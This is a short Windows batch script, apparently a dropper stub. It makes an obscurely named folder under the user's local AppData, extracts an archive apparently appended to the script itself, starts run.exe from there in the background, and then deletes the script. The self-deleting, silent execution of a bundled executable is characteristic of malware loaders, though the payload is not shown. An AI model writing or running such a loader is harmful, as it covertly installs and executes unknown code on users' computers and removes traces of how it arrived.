@echo off
set "d=%localappdata%\ab12"
md "%d%"
tar.exe -C "%d%" -x -f "%~f0"
start /b "" "%d%\run.exe"
del "%~f0"
